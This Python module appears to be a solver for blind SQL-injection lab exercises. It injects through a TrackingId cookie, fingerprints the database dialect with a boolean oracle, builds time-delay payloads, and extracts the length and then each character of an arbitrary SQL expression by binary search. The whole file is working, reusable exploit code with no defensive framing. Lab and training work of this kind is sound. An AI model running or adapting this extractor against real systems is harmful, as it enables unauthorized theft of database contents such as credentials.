from __future__ import annotations

import argparse
import sys
from typing import Callable

from ..client import Target, base_parser
from .dialects import CANDIDATES, Dialect

Oracle = Callable[[Dialect, str], bool]
MakeOracle = Callable[[Target, str], Oracle]


def arg_parser() -> argparse.ArgumentParser:
    ap = argparse.ArgumentParser(parents=[base_parser()])
    ap.add_argument("--tracking-id")
    return ap


def detect(oracle: Oracle) -> Dialect | None:
    for dialect in CANDIDATES:
        fp = dialect.fingerprint
        if fp and oracle(dialect, fp.format(v=1)) and not oracle(dialect, fp.format(v=0)):
            return dialect
    return None


def time_payload(prefix: str, cond: str, d: Dialect, delay: int) -> str:
    return f"{prefix}{d.time_tmpl.format(cond=cond, n=delay)}{d.comment}"


def extract_length(ask: Callable[[str], bool], expr: str, d: Dialect, max_len: int = 40) -> int:
    lo, hi = 0, max_len
    while lo < hi:
        mid = (lo + hi + 1) // 2
        if ask(f"{d.length}(({expr}))>={mid}"):
            lo = mid
        else:
            hi = mid - 1
    return lo


def extract_char(ask: Callable[[str], bool], expr: str, pos: int, d: Dialect, lo: int = 32, hi: int = 126) -> str:
    while lo < hi:
        mid = (lo + hi) // 2
        if ask(f"{d.ascii}({d.substr}(({expr}),{pos},1))>{mid}"):
            lo = mid + 1
        else:
            hi = mid
    return chr(lo)


def extract_string(
    ask: Callable[[str], bool],
    expr: str,
    d: Dialect,
    max_len: int = 40,
    on_char: Callable[[int, str], None] | None = None,
) -> str:
    n = extract_length(ask, expr, d, max_len)
    chars: list[str] = []
    for pos in range(1, n + 1):
        ch = extract_char(ask, expr, pos, d)
        chars.append(ch)
        if on_char:
            on_char(pos, ch)
    return "".join(chars)


def solve(target: Target, args: argparse.Namespace, make_oracle: MakeOracle, expr: str) -> None:
    tracking_id = args.tracking_id or target.grab_cookie("TrackingId")
    if not tracking_id:
        sys.exit("no TrackingId from server; pass --tracking-id")
    oracle = make_oracle(target, tracking_id)
    dialect = detect(oracle)
    if dialect is None:
        sys.exit("could not fingerprint the database dialect")
    print("dialect:", dialect.name)
    ask = lambda condition: oracle(dialect, condition)
    value = extract_string(ask, expr, dialect, on_char=lambda i, c: print(f"[{i:2}] {c!r}"))
    print("\nrecovered:", value)
